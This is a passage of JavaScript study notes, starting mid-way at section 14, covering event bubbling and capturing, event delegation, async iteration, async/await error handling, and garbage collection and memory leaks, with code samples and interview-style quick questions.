## ⚙️ 14. Bubbling + Delegation Example (Dynamic Elements)

```js
document.addEventListener("click", e => {
  if (e.target.matches(".delete-btn")) {
    console.log("Delete:", e.target.dataset.id)
  }
})
```

✅ Works even for elements added later
✅ Core pattern in frameworks like React’s synthetic event system

---

## ⚙️ 15. Capturing Example in Action

```js
document.body.addEventListener("click", () => console.log("body capture"), true)
document.body.addEventListener("click", () => console.log("body bubble"))
button.addEventListener("click", () => console.log("button"))
```

Clicking button:

```
body capture
button
body bubble
```

---

## ⚙️ 16. Combining Capture + Bubble

You can register multiple listeners for both phases.

```js
div.addEventListener("click", captureHandler, true)
div.addEventListener("click", bubbleHandler, false)
```

Both will run — one in the capture, one in bubble phase.

---

## ⚙️ 17. Event Flow Visualization

```
📍 Click button
┌─────────────────────────────────────────────┐
│ Capturing: document → body → div → button   │
│ Target: button                              │
│ Bubbling: button → div → body → document    │
└─────────────────────────────────────────────┘
```

---

## 🧱 18. Special Case — Shadow DOM

In Shadow DOM, bubbling stops at the shadow root unless `composed: true` is set on the event.

```js
new CustomEvent("my-event", { bubbles: true, composed: true })
```

---

## ⚙️ 19. Event Flow Control Summary

| Action                        | Effect                                                      |
| ----------------------------- | ----------------------------------------------------------- |
| `stopPropagation()`           | Stops bubbling (but not other listeners)                    |
| `stopImmediatePropagation()`  | Stops bubbling + all remaining listeners on same node       |
| `preventDefault()`            | Cancels native action (e.g., form submit)                   |
| `return false` *(old jQuery)* | Equivalent to both `preventDefault()` + `stopPropagation()` |

---

## ⚡ 20. Real Interview-Style Example

### Question:

Why does this log twice?

```js
<div id="parent">
  <button id="child">Click</button>
</div>

parent.addEventListener('click', () => console.log('parent'))
child.addEventListener('click', () => console.log('child'))
```

### Output:

```
child
parent
```

✅ Because of **bubbling phase** — child click bubbles up to parent.

---

## 🧠 21. Rapid Fire (Interview Mode)

| Question                                             | Answer                                                      |
| ---------------------------------------------------- | ----------------------------------------------------------- |
| How many phases in event propagation?                | 3 (capture, target, bubble)                                 |
| What’s the default phase for addEventListener?       | Bubbling                                                    |
| How to enable capturing?                             | Pass `true` or `{ capture: true }`                          |
| How to stop propagation?                             | `event.stopPropagation()`                                   |
| Difference between stopPropagation & preventDefault? | One stops flow, one stops action                            |
| Do all events bubble?                                | No (`focus`, `blur`, `mouseenter`, etc. don’t)              |
| What’s event delegation?                             | Handle child events via parent listener                     |
| Can capture and bubble run together?                 | Yes, if both registered                                     |
| How to get the original event source?                | `event.target`                                              |
| What’s `event.currentTarget`?                        | Element whose handler is currently executing                |
| React’s event system uses bubbling or capturing?     | Synthetic bubbling phase                                    |
| What’s `{ passive: true }`?                          | Listener can’t call preventDefault() (improves scroll perf) |

---

## ⚙️ 22. Summary Table

| Phase         | Description                   | Example             | `eventPhase` |
| ------------- | ----------------------------- | ------------------- | ------------ |
| **Capturing** | Downward from root to target  | `{ capture: true }` | 1            |
| **Target**    | On the event’s origin element | Target itself       | 2            |
| **Bubbling**  | Upward back to root           | Default phase       | 3            |

---

# ⚡ Final Takeaway

✅ **Event Capturing** → top-down
✅ **Event Bubbling** → bottom-up
✅ **Event Delegation** → leverage bubbling for efficient handling
✅ Use `stopPropagation()` or `stopImmediatePropagation()` to block flow
✅ Always know your phase — they define handler execution order

---

**One-line summary:**

> “In JavaScript, events start from the top (capture), reach the target, then bubble back up (bubble).”

---

# **JavaScript: Event Delegation (Full Deep-Dive)**

---

## **1. Core Definition**

**Event Delegation** is a pattern in JavaScript where instead of attaching event listeners to multiple individual child elements, you attach **a single listener to their parent** — and use **event bubbling** to detect which child triggered it.

> **In short:**
> Handle all similar events in one place — at a common ancestor.

---

## **2. Why It Works**

Event delegation works because of **Event Bubbling**, a core part of the DOM event model.

When an event (like `click`) occurs on an element:

1. It first triggers **on the target element**.
2. Then **bubbles up** through its ancestors (parent → document → window).
3. Each ancestor can **listen** and **react** to it.

This allows the parent to “catch” events from children — even if the children were added later dynamically.

---

## **3. Example Without Delegation**

You have a list of items, and you want to handle clicks on each one.

```html
<ul id="menu">
  <li>Home</li>
  <li>About</li>
  <li>Contact</li>
</ul>

<script>
  const items = document.querySelectorAll('#menu li');
  items.forEach(li => {
    li.addEventListener('click', () => {
      console.log(li.textContent);
    });
  });
</script>
```

### **Problem**

* Adds **multiple listeners** (1 per `li`)
* Not efficient for large lists
* Dynamically added `li` elements won’t have the listener

---

## **4. Example With Event Delegation**

Attach **one** listener to the parent instead:

```js
document.getElementById('menu').addEventListener('click', e => {
  if (e.target.tagName === 'LI') {
    console.log(e.target.textContent);
  }
});
```

Now:

* Only **one listener**
* Works for **future elements** dynamically inserted
* Lower **memory usage**

---

## **5. Event Flow Refresher**

Event phases in the DOM:

| Phase            | Direction     | Description                             |
| ---------------- | ------------- | --------------------------------------- |
| **1. Capturing** | Root → Target | Event goes down from document to target |
| **2. Target**    | —             | Event fires on target element           |
| **3. Bubbling**  | Target → Root | Event bubbles up to ancestors           |

Default listeners listen in **bubbling phase** unless specified otherwise.

---

## **6. How Event Delegation Works Internally**

1. User clicks child `<li>`
2. Browser dispatches event → travels down (capture) then up (bubble)
3. Parent `<ul>`’s listener receives the event
4. Inside handler, `event.target` refers to **the original element** clicked
   (not the parent)
5. You check if `event.target` matches the selector

---

## **7. The Key Properties**

| Property                           | Description                                     |
| ---------------------------------- | ----------------------------------------------- |
| `event.target`                     | The **actual element** that triggered the event |
| `event.currentTarget`              | The **element the listener is attached to**     |
| `event.stopPropagation()`          | Stops the event from bubbling further           |
| `event.stopImmediatePropagation()` | Stops all other listeners on the same element   |

---

### **Example: target vs currentTarget**

```js
document.querySelector('#menu').addEventListener('click', e => {
  console.log('target:', e.target);
  console.log('currentTarget:', e.currentTarget);
});
```

Clicking `<li>` logs:

```
target: <li>About</li>
currentTarget: <ul id="menu">...</ul>
```

---

## **8. Dynamic Element Handling**

With delegation, you can handle elements **added later**:

```js
document.body.addEventListener('click', e => {
  if (e.target.matches('.btn')) {
    console.log('Button clicked:', e.target.textContent);
  }
});

// Add new button dynamically
const btn = document.createElement('button');
btn.className = 'btn';
btn.textContent = 'New Button';
document.body.appendChild(btn);
```

✅ Works immediately — no extra `addEventListener()` needed.

---

## **9. Matching Multiple Selectors**

Use `Element.matches()` for precise targeting:

```js
document.addEventListener('click', e => {
  if (e.target.matches('.delete-btn')) handleDelete(e.target);
  if (e.target.matches('.edit-btn')) handleEdit(e.target);
});
```

---

## **10. Performance Comparison**

| Method                   | Listeners           | Dynamic Support | Memory Usage | Maintenance |
| ------------------------ | ------------------- | --------------- | ------------ | ----------- |
| **Individual Listeners** | Many                | ❌               | High         | Hard        |
| **Delegation**           | One (per container) | ✅               | Low          | Easy        |

Delegation becomes critical when rendering:

* Lists (hundreds of elements)
* Dynamic UIs (React, Vue before hydration)
* Tables, forms, chat messages, etc.

---

## **11. Limiting Event Scope**

Sometimes events bubble too far (e.g., up to `document`).

You can restrict the scope:

```js
menu.addEventListener('click', e => {
  const item = e.target.closest('li');
  if (item && menu.contains(item)) {
    console.log('Clicked:', item.textContent);
  }
});
```

Here `closest()` safely traverses upward to find the nearest match.

---

## **12. Stop Bubbling**

If you want to prevent other handlers from triggering:

```js
element.addEventListener('click', e => {
  e.stopPropagation(); // stops further bubbling
});
```

Use carefully — breaking the chain defeats delegation benefits.

---

## **13. Use Cases**

| Scenario                     | Example                                 |
| ---------------------------- | --------------------------------------- |
| **Dynamic lists**            | Infinite scroll comments, notifications |
| **Forms**                    | Validation, error highlighting          |
| **Tables**                   | Sorting, cell editing                   |
| **UI Controls**              | Buttons inside modals or cards          |
| **Document-level Shortcuts** | Global key/mouse handlers               |

---

## **14. Common Mistakes**

| Mistake                                     | Explanation                                 |
| ------------------------------------------- | ------------------------------------------- |
| Using `event.target` without selector check | Leads to false triggers (e.g., inner spans) |
| Forgetting `e.target.closest()`             | Causes mismatched targets                   |
| Attaching to wrong ancestor                 | Event might not bubble up that far          |
| Using `stopPropagation()` everywhere        | Breaks delegation                           |
| Not cleaning up listeners                   | May cause memory leaks on detached parents  |

---

## **15. Real-World Example (Todo List)**

```html
<ul id="todos">
  <li><button class="delete">❌</button> Task 1</li>
  <li><button class="delete">❌</button> Task 2</li>
</ul>
```

```js
const list = document.getElementById('todos');

list.addEventListener('click', e => {
  if (e.target.matches('.delete')) {
    e.target.closest('li').remove();
  }
});
```

✅ Single listener
✅ Handles new `<li>` additions
✅ Clean, performant, simple

---

## **16. Event Capturing vs Bubbling Delegation**

```js
element.addEventListener('click', handler, true); // capture phase
element.addEventListener('click', handler, false); // bubble phase
```

Delegation typically uses **bubbling phase** (`false`), because children trigger first, then parents catch it.

Use capture phase (`true`) only for **intercepting early** events (e.g., analytics, security, form blocking).

---

## **17. Rapid Fire Interview Questions**

### **Basics**

1. What is event delegation?
2. How does event bubbling enable it?
3. What’s the difference between `event.target` and `event.currentTarget`?
4. What method checks if an element matches a selector?
5. Why is event delegation memory-efficient?

---

### **Intermediate**

6. Can event delegation work for dynamically added elements?
7. How to stop event propagation?
8. Why shouldn’t we rely on `innerHTML` for delegated handlers?
9. What is the capturing phase?
10. What happens if multiple listeners are attached to parent and child?

---

### **Advanced**

11. Can you delegate keyboard events effectively?
12. What’s the role of `closest()` in delegation?
13. How does event delegation improve React/Vue performance before hydration?
14. Why doesn’t event delegation work for non-bubbling events like `blur`?
15. How can you delegate for multiple unrelated selectors?

---

## **18. Non-Bubbling Events**

Not all events bubble!
You **can’t delegate** the following by default:

| Non-Bubbling Events         | Notes                                |
| --------------------------- | ------------------------------------ |
| `blur` / `focus`            | Use `focusin` / `focusout` instead   |
| `mouseenter` / `mouseleave` | Use `mouseover` / `mouseout` instead |
| `load` / `unload`           | Don’t bubble                         |
| `scroll`                    | Does not bubble (per element)        |

---

### **Example Fix for Focus Events**

```js
form.addEventListener('focusin', e => {
  console.log('Focused:', e.target);
});
```

`focusin` bubbles, unlike `focus`.

---

## **19. Debugging Tip**

To visualize bubbling:

```js
document.body.addEventListener('click', e => {
  console.log(`Bubbled through: ${e.target.tagName} → ${e.currentTarget.tagName}`);
});
```

Inspect console to see the path of propagation.

---

## **20. Summary Table**

| Concept            | Explanation                                                      |
| ------------------ | ---------------------------------------------------------------- |
| **Definition**     | Single parent handles events from multiple children              |
| **Core Mechanism** | Event bubbling                                                   |
| **Main Property**  | `event.target`                                                   |
| **Advantages**     | Fewer listeners, dynamic element support, better performance     |
| **Limitation**     | Doesn’t work with non-bubbling events                            |
| **Common Fix**     | Use `closest()` for matching, `focusin`/`mouseover` alternatives |

---

## **21. Visual Diagram**

```
Click on <li>
       |
       ▼
Event fires on LI (target phase)
       |
       ▼
Bubbles up → UL → BODY → DOCUMENT → WINDOW
       |
       ▼
UL listener catches it
Uses e.target to identify which LI was clicked
```

---

## **22. Final Recap**

* **Event delegation** = one listener handles many children
* Powered by **event bubbling**
* Reduces **memory & CPU overhead**
* Handles **dynamically added elements**
* Use `e.target` or `e.target.closest()` to identify source
* Doesn’t work for **non-bubbling events**
* Use **focusin / mouseover** alternatives when needed

---

## **23. One-Line Summary**

> **Event Delegation = One parent listener + Bubbling magic = Efficient, scalable event handling.**

# ⚙️ **Async Iteration in JavaScript — `for await...of` Full Deep-Dive**

Async iteration is one of the **most elegant and misunderstood ES2018 (ES9)** features.
It bridges **Promises + Iterables**, letting you process asynchronous data streams **sequentially and cleanly** — without nested `.then()` chains or callback hell.

We’ll break it down completely:

> What async iteration is, how `for await...of` works internally, the difference between sync and async iterables, real use cases, and all the tricky edge cases interviewers love.

---

## 🧠 1. The Big Idea

Normally, `for...of` works with **synchronous iterables** like arrays, maps, or strings:

```js
for (const x of [1, 2, 3]) console.log(x)
```

But what if the data arrives **asynchronously** — like from APIs, streams, or delays?

That’s where **asynchronous iterables** and **`for await...of`** come in.

---

### In Short

| Type                       | Works With                     | Example Syntax                            |
| -------------------------- | ------------------------------ | ----------------------------------------- |
| **Synchronous Iteration**  | Arrays, strings, sets          | `for (const item of iterable)`            |
| **Asynchronous Iteration** | Async data (Promises, streams) | `for await (const item of asyncIterable)` |

---

## ⚙️ 2. The Problem It Solves

Without async iteration, asynchronous loops are clunky:

```js
const promises = [fetch('/a'), fetch('/b'), fetch('/c')]

for (const p of promises) {
  const res = await p // ❌ SyntaxError (cannot use await in non-async context)
}
```

You’d need to do:

```js
for (const p of promises) {
  p.then(res => console.log(res))
}
```

Or ugly chaining.

✅ `for await...of` makes this clean and sequential:

```js
for await (const res of promises) {
  console.log(res.url)
}
```

---

## ⚙️ 3. Async Iterables — Core Definition

An **async iterable** is an object that implements the method:

```js
obj[Symbol.asyncIterator]()
```

and returns an **async iterator** (an object with an `async next()` method).

### Example:

```js
const asyncIterable = {
  async *[Symbol.asyncIterator]() {
    yield "A"
    yield "B"
    yield "C"
  }
}

for await (const val of asyncIterable) {
  console.log(val)
}
```

✅ Output:

```
A
B
C
```

---

## ⚙️ 4. Async Generator Functions (`async function*`)

Async generator functions are the easiest way to create async iterables.

```js
async function* count() {
  for (let i = 1; i <= 3; i++) {
    await new Promise(r => setTimeout(r, 500))
    yield i
  }
}

for await (const n of count()) {
  console.log(n)
}
```

✅ Output (1 per 0.5s):

```
1
2
3
```

💡 Each `yield` waits until the previous value is fully processed before continuing.

---

## ⚙️ 5. Internal Flow of `for await...of`

Here’s what happens behind the scenes:

```js
for await (const value of iterable) {
  console.log(value)
}
```

### Steps:

1. Calls `iterable[Symbol.asyncIterator]()`
2. Waits for `iterator.next()` Promise to resolve.
3. Extracts `{ value, done }`.
4. If `done === false`, executes loop body.
5. Continues until done is `true`.

---

### Equivalent Manual Implementation:

```js
const iterator = iterable[Symbol.asyncIterator]()
while (true) {
  const { value, done } = await iterator.next()
  if (done) break
  console.log(value)
}
```

✅ `for await...of` is just a cleaner abstraction.

---

## ⚙️ 6. Async vs Sync Iterables

| Concept          | Sync Iterable     | Async Iterable             |
| ---------------- | ----------------- | -------------------------- |
| Symbol           | `Symbol.iterator` | `Symbol.asyncIterator`     |
| `next()` returns | `{ value, done }` | `Promise<{ value, done }>` |
| Used in          | `for...of`        | `for await...of`           |
| Example          | `[1,2,3]`         | Async generators, streams  |

---

## ⚙️ 7. Async Iteration over Promises

You can use `for await...of` directly on an array of promises:

```js
const promises = [
  Promise.resolve(1),
  Promise.resolve(2),
  Promise.resolve(3)
]

for await (const val of promises) {
  console.log(val)
}
```

✅ Output:

```
1
2
3
```

The loop **awaits each promise** automatically.

---

## ⚙️ 8. Sequential vs Parallel Processing

### Sequential (via `for await...of`)

```js
for await (const result of urls.map(fetch)) {
  console.log(await result.text())
}
```

* Each iteration waits for the previous one to complete.

### Parallel (via `Promise.all`)

```js
const results = await Promise.all(urls.map(fetch))
```

* All fetches happen at once.

✅ Choose **sequential** if order matters or operations depend on each other.
✅ Choose **parallel** if they are independent.

---

## ⚙️ 9. Real-World Example — Paginated API

```js
async function* getPages() {
  let page = 1
  while (page <= 3) {
    const res = await fetch(`/api/data?page=${page}`)
    yield await res.json()
    page++
  }
}

for await (const data of getPages()) {
  console.log("Page:", data)
}
```

✅ Automatically fetches and yields each page in sequence.
✅ No manual `await` chaining.

---

## ⚙️ 10. Example — Async Stream Processing

Async iterators are the foundation of **Node.js streams**.

```js
for await (const chunk of fs.createReadStream("file.txt")) {
  console.log("Chunk:", chunk)
}
```

✅ Reads file chunks **asynchronously**
✅ Doesn’t block main thread
✅ Used under the hood by Node stream APIs

---

## ⚙️ 11. Combining with `yield*`

You can delegate inside async generators:

```js
async function* allData() {
  yield* fetchUsers()
  yield* fetchPosts()
}
for await (const data of allData()) console.log(data)
```

---

## ⚙️ 12. Error Handling in Async Iteration

You can use `try/catch` inside or outside:

```js
async function* faulty() {
  yield 1
  throw new Error("Boom!")
}

try {
  for await (const val of faulty()) console.log(val)
} catch (e) {
  console.error("Caught:", e.message)
}
```

✅ `for await...of` properly handles rejections and exceptions.

---

## ⚙️ 13. Closing Async Iteration Early

If you `break` or `return` early,
the iterator’s `return()` method (if defined) is called for cleanup.

```js
async function* stream() {
  try {
    yield 1; yield 2; yield 3
  } finally {
    console.log("Stream closed")
  }
}

for await (const val of stream()) {
  console.log(val)
  if (val === 2) break
}
// Output:
// 1
// 2
// Stream closed
```

---

## ⚙️ 14. Mixing Sync + Async Generators

You can easily chain sync data with async flow:

```js
async function* combined() {
  yield* [1, 2, 3]
  yield await Promise.resolve(4)
  yield 5
}

for await (const val of combined()) console.log(val)
// 1 2 3 4 5
```

---

## ⚙️ 15. Async Iterable Helpers (Manual)

Sometimes, you want to convert something into an async iterable.

```js
function toAsync(iterable) {
  return {
    async *[Symbol.asyncIterator]() {
      for (const item of iterable) yield await item
    }
  }
}
```

Usage:

```js
const asyncIter = toAsync([Promise.resolve(1), Promise.resolve(2)])
for await (const x of asyncIter) console.log(x)
```

---

## ⚙️ 16. Practical Use Cases

| Scenario                               | Why Use Async Iteration                 |
| -------------------------------------- | --------------------------------------- |
| **Pagination / Cursor APIs**           | Fetch pages one at a time               |
| **Web Streams / Node Streams**         | Process chunks sequentially             |
| **Event sources (WebSocket, SSE)**     | Consume continuous async data           |
| **Async polling loops**                | Periodic updates cleanly                |
| **Async generators for retry / delay** | Implement exponential backoff elegantly |

---

## ⚙️ 17. Async Iteration vs Observables (RxJS)

| Feature               | Async Iterator              | Observable                    |
| --------------------- | --------------------------- | ----------------------------- |
| Pull model            | ✅ Consumer pulls (`next()`) | ❌ Push model (emitter pushes) |
| Backpressure handling | ✅ Built-in                  | ❌ Must be managed manually    |
| Native support        | ✅ (ES2018+)                 | ❌ External library            |
| Example usage         | `for await...of`            | `.subscribe()`                |

---

## ⚙️ 18. Advanced: Async Iterator Protocol

An **async iterator object** must implement:

```js
{
  next(): Promise<{ value, done }>
  return?(): Promise<{ done: true }>
  throw?(): Promise<never>
}
```

Example:

```js
const asyncIter = {
  i: 0,
  async next() {
    if (this.i < 3) return { value: this.i++, done: false }
    return { done: true }
  }
}
```

You can consume it:

```js
for await (const val of asyncIter) console.log(val)
```

---

## ⚙️ 19. Microtask Behavior

Each `await` inside the loop pauses the iteration until the promise resolves.
So async iteration proceeds **step by step**, respecting event loop microtasks.

---

## ⚙️ 20. Rapid Fire (Interview Mode)

| Question                                            | Answer                                          |
| --------------------------------------------------- | ----------------------------------------------- |
| What is `for await...of`?                           | Async version of `for...of` for async iterables |
| What protocol must async iterables follow?          | Must have `[Symbol.asyncIterator]` method       |
| What does `next()` return?                          | A Promise resolving to `{ value, done }`        |
| Difference between `for...of` and `for await...of`? | Async vs sync data consumption                  |
| Can you use it on an array of Promises?             | Yes                                             |
| Async generator syntax?                             | `async function* name() {}`                     |
| Can async generators yield Promises?                | Yes                                             |
| What happens on break?                              | Calls iterator’s `return()` for cleanup         |
| Can you mix sync and async yields?                  | Yes                                             |
| Used in Node.js where?                              | Streams (`for await...of stream`)               |

---

## ⚙️ 21. Summary Table

| Concept         | Synchronous       | Asynchronous                 |
| --------------- | ----------------- | ---------------------------- |
| Symbol          | `Symbol.iterator` | `Symbol.asyncIterator`       |
| Iterator Return | `{ value, done }` | `Promise<{ value, done }>`   |
| Loop Keyword    | `for...of`        | `for await...of`             |
| Yield Source    | `function*`       | `async function*`            |
| Await Allowed   | ❌                 | ✅                            |
| Example         | `[1,2,3]`         | `fetchStream()`, async pages |

---

# ⚡ Final Takeaway

✅ `for await...of` = clean, sequential consumption of async data.
✅ Works with Promises, async generators, and streams.
✅ Replaces `.then()` chains and manual loops.
✅ Fully integrated with event loop & microtask scheduling.

**Rule of Thumb:**

> “Use `for...of` for arrays.
> Use `for await...of` for promises or streams.”

---



---

# ** async/await & Error Handling**

---

## **1️⃣ What async/await Really Does**

### **async function**

Declaring a function with `async` **always makes it return a Promise**, no matter what.

```js
async function f() {
  return 10;
}
console.log(f()); // Promise { 10 }
```

Equivalent to:

```js
function f() {
  return Promise.resolve(10);
}
```

---

### **await keyword**

`await`:

* **Pauses** execution *inside* an async function.
* **Waits** for the Promise to settle.
* **Unwraps** the resolved value or **throws** if the Promise rejects.

Example:

```js
async function demo() {
  const val = await Promise.resolve(5);
  console.log(val); // 5
}
```

> Behind the scenes, the function **suspends** at the `await` and resumes when the promise settles — using the **microtask queue** (not blocking the thread).

---

## **2️⃣ async = Syntactic Sugar for Promises**

This:

```js
async function f() {
  const result = await doSomething();
  return result;
}
```

is equivalent to:

```js
function f() {
  return doSomething()
    .then(result => result)
    .catch(err => Promise.reject(err));
}
```

---

## **3️⃣ Execution Flow Example**

```js
async function example() {
  console.log('1');
  await Promise.resolve();
  console.log('2');
}
example();
console.log('3');
```

Output:

```
1
3
2
```

Explanation:

* `async` runs synchronously until first `await`.
* `await` yields control (microtask scheduled).
* After the current call stack empties, microtasks resume — hence `2` logs last.

---

## **4️⃣ Error Handling (Core Rule)**

`await` automatically unwraps or throws — so handle errors using `try...catch` or `.catch()`.

### **Using try/catch**

```js
async function load() {
  try {
    const data = await fetch('/bad-url');
    console.log(await data.json());
  } catch (err) {
    console.error('Failed:', err.message);
  }
}
```

### **Using .catch()**

```js
load().catch(err => console.error('Error:', err));
```

Both are valid; `try/catch` keeps scope-local handling; `.catch()` is good for chaining or top-level errors.

---

## **5️⃣ Async Error Propagation**

Inside async, **throw = reject**.

```js
async function fail() {
  throw new Error('boom');
}
fail().catch(e => console.log(e.message)); // "boom"
```

When an exception is thrown in an async function:

* The function’s returned Promise **rejects** with that error.
* You can catch it via `try/catch` (inside) or `.catch()` (outside).

---

## **6️⃣ Sequential vs Parallel Execution**

### **Sequential await (slow)**

```js
const a = await fetch(url1);
const b = await fetch(url2);
```

`b` starts **after** `a` completes. If both can run independently, you waste time.

---

### **Parallel Execution**

Run both at once using **Promise.all**:

```js
const [a, b] = await Promise.all([fetch(url1), fetch(url2)]);
```

Or **fire and forget**:

```js
const a = fetch(url1);
const b = fetch(url2);
const [r1, r2] = await Promise.all([a, b]);
```

✅ `Promise.all` runs in parallel
⚠️ `await`ing sequentially loses concurrency

---

## **7️⃣ Promise.all vs Promise.allSettled vs Promise.race**

| Method                 | Behavior                                       | Use Case                   |
| ---------------------- | ---------------------------------------------- | -------------------------- |
| `Promise.all()`        | Rejects immediately if any promise rejects     | All must succeed           |
| `Promise.allSettled()` | Waits for all (fulfilled or rejected)          | Collect all results safely |
| `Promise.race()`       | Resolves/rejects on **first settled**          | Compete requests           |
| `Promise.any()`        | Resolves on first success; rejects if all fail | Fallback logic             |

Example:

```js
const [a, b] = await Promise.all([p1, p2]); // all or nothing
```

---

## **8️⃣ Top-Level await**

`await` works **only inside async functions**, except in **ES modules** or REPL environments.

```js
// Works in modules
const res = await fetch('/data.json');
console.log(await res.json());
```

If you try `await` in a normal script outside async — `SyntaxError`.

---

## **9️⃣ Handling Multiple Errors Gracefully**

With `Promise.all`, one rejection rejects everything:

```js
try {
  const [a, b] = await Promise.all([p1, p2]);
} catch (err) {
  console.log('At least one failed:', err);
}
```

Use `Promise.allSettled()` to collect results regardless of success/failure:

```js
const results = await Promise.allSettled([p1, p2, p3]);
for (const r of results) {
  if (r.status === 'fulfilled') console.log(r.value);
  else console.error('Failed:', r.reason);
}
```

---

## **🔟 Nested async Pitfalls**

### **Don’t forget `await`**

If you forget to `await`, you just get a Promise object:

```js
async function main() {
  const data = fetchData(); // missing await
  console.log(data); // Promise {<pending>}
}
```

---

### **Async inside loops**

`await` inside a `for` runs sequentially:

```js
for (const url of urls) {
  await fetch(url); // runs one after another
}
```

If they can be parallelized:

```js
await Promise.all(urls.map(fetch));
```

---

## **11️⃣ Unhandled Rejection**

If you forget to catch a rejected async call:

```js
async function boom() { throw new Error('fail'); }
boom();
```

You’ll get:

```
UnhandledPromiseRejectionWarning
```

Fix: either use `.catch()` or wrap in `try/catch` inside another async.

---

## **12️⃣ Mixing async/await with then/catch**

They’re interoperable:

```js
async function run() {
  const res = await fetch('data.json').then(r => r.json());
  console.log(res);
}
```

But mixing styles inconsistently leads to confusion. Prefer one style (usually `async/await`).

---

## **13️⃣ Common Gotchas**

| Gotcha                            | Explanation                         |
| --------------------------------- | ----------------------------------- |
| Forgetting `await`                | Returns unresolved Promise          |
| Awaiting sequentially             | Slower if not dependent             |
| Unhandled rejection               | Async throws are promise rejections |
| Top-level `await` only in modules | SyntaxError otherwise               |
| Async callbacks in array methods  | `map` doesn’t await by default      |

Example:

```js
[1, 2, 3].forEach(async n => {
  await delay(1000);
  console.log(n);
});
```

→ All fire immediately, not sequentially!
Use a `for...of` + `await` for sequential async work.

---

## **14️⃣ Performance Patterns**

### **Parallel Fetch Pattern**

```js
const tasks = [url1, url2, url3].map(fetch);
const responses = await Promise.all(tasks);
```

### **Timeout Guard**

```js
const timeout = ms => new Promise(r => setTimeout(() => r('timeout'), ms));
const result = await Promise.race([fetch(url), timeout(5000)]);
```

---

## **15️⃣ Rapid-Fire Q/A**

**Q:** What does an async function return?
**A:** Always a Promise.

**Q:** What happens when you `await` a non-promise value?
**A:** It’s wrapped in `Promise.resolve(value)`.

**Q:** How do you catch async errors?
**A:** `try/catch` or `.catch()`.

**Q:** Can `await` work outside async?
**A:** Only in modules (top-level await).

**Q:** Why use `Promise.all`?
**A:** To run promises in parallel and wait for all results.

**Q:** If one Promise rejects in `Promise.all`, what happens?
**A:** Entire `Promise.all` rejects immediately.

**Q:** How to get all results even if some fail?
**A:** Use `Promise.allSettled`.

**Q:** How to run `p1` and `p2` in parallel and get results?
**A:** `const [r1, r2] = await Promise.all([p1, p2]);`.

**Q:** What’s the difference between `await` and `.then()`?
**A:** Same underlying behavior — `await` is syntactic sugar for chaining `.then()`.

**Q:** Is async/await blocking?
**A:** No — it yields execution back to the event loop, runs via microtasks.

---

## **16️⃣ Microtask Detail**

When a Promise resolves, its continuation runs **after** current synchronous code but **before** macrotasks (like `setTimeout`).

```js
setTimeout(() => console.log('timeout'));
Promise.resolve().then(() => console.log('promise'));
console.log('sync');
```

Output:

```
sync
promise
timeout
```

`await` works on the same microtask queue as `.then()`.

---

## **17️⃣ Error Propagation Example**

```js
async function a() { throw new Error('A'); }
async function b() { await a(); }
b().catch(e => console.log('Caught:', e.message));
// Caught: A
```

Errors bubble up automatically through awaited chains.

---

## **18️⃣ Interview Summary**

> “`async` makes a function return a Promise.
> `await` pauses execution until a Promise resolves or rejects.
> Use `try/catch` for local async errors or `.catch()` for global ones.
> Run independent async operations with `Promise.all()` to maintain parallelism.”

---

## **19️⃣ Mnemonic Rule**

> **“`async` wraps, `await` unwraps — and both yield control.”**

---



---

# ** Memory, References & Garbage Collection (GC)**

---

## **1️⃣ Definition**

JavaScript manages memory automatically through **reachability-based garbage collection**.

* Memory is **allocated** when values (objects, arrays, functions) are created.
* Memory is **freed** when those values become **unreachable** from the “root set”.

**Key idea:**

> GC doesn’t care about *scope*, *emptiness*, or *usage* — only *reachability*.

---

## **2️⃣ GC Algorithm — Mark & Sweep**

Most modern JS engines (V8, SpiderMonkey, Chakra) use variants of **Mark-and-Sweep**.

### **Steps**

1. **Mark phase:** Start from root objects (`globalThis`, active closures, stack, current tasks) and mark all reachable objects.
2. **Sweep phase:** Everything not marked → unreachable → collected.
3. **Compact phase (optional):** Move survivors to reduce heap fragmentation.

```
Roots (globalThis)
   ↓
 Reachable objects (marked)
   ↓
 Unmarked (garbage) swept out
```

---

## **3️⃣ Reachability — What Keeps Memory Alive**

An object stays alive when:

| Source                              | Example                                |
| ----------------------------------- | -------------------------------------- |
| **Global variable**                 | `window.user = {...}`                  |
| **Active stack frame**              | Local vars inside running functions    |
| **Closures**                        | Inner function references outer vars   |
| **Object graph references**         | `{ child: obj }` keeps `obj` reachable |
| **Event listeners**                 | Registered callbacks hold references   |
| **Timers / Promises / async tasks** | Scheduled callbacks hold closures      |
| **Web APIs**                        | DOM nodes linked to JS objects         |

---

## **4️⃣ What Makes It Unreachable**

* All references to it are dropped or overwritten.
* No active closures or pending callbacks refer to it.
* No global property or WeakMap entry keeps it.

---

## **5️⃣ Common Memory Leaks (Real-World Traps)**

### 🧩 **1. Globals**

```js
window.data = { huge: new Array(1e6) }; // never collected
```

### 🕓 **2. Forgotten timers**

```js
const id = setInterval(() => { /* references outer vars */ }, 1000);
// leak until clearInterval(id)
```

### 🎯 **3. Unremoved event listeners**

```js
button.addEventListener("click", onClick);
// if button removed from DOM but listener not removed → leak
```

### 📦 **4. Closures capturing heavy data**

```js
function outer() {
  const big = new Array(1e6);
  return () => console.log("hi"); // closure keeps big alive
}
```

### 💾 **5. Growing caches / maps**

```js
const cache = {};
cache[user.id] = user; // never cleared
```

### 🧱 **6. Detached DOM nodes**

```js
let node = document.getElementById("x");
node.remove();
```

If `node` variable still points to it → memory not freed.

---

## **6️⃣ Leak Patterns You Must Recognize**

| Pattern                  | Root Cause                          |
| ------------------------ | ----------------------------------- |
| Detached DOM             | JS references removed DOM nodes     |
| Long-lived closures      | Captured large data unintentionally |
| Timers / intervals       | Never cleared, keep closure alive   |
| Growing arrays/maps      | No cleanup logic                    |
| Forgotten event handlers | Still subscribed to old nodes       |

---

## **7️⃣ Tools to Prevent Leaks — WeakMap & WeakSet**

### **WeakMap**

* Keys are **weakly held**: if key object becomes unreachable, entry auto-removes.
* Non-iterable by design (so you can’t accidentally retain keys).

```js
let obj = { id: 1 };
const wm = new WeakMap();
wm.set(obj, "metadata");
obj = null; // key gone → entry gone automatically
```

### **WeakSet**

* Same idea for sets of objects.

**Use cases**

* Caching results bound to object lifetime.
* Attaching private metadata.
* Avoiding explicit cleanup.

---

## **8️⃣ Memory-Safe Coding Habits**

1. **Clear timers and intervals**

   ```js
   const id = setInterval(fn, 1000);
   clearInterval(id);
   ```

2. **Remove event listeners**

   ```js
   elem.removeEventListener("click", handler);
   ```

3. **Nullify large references after use**

   ```js
   data = null;
   domNode = null;
   ```

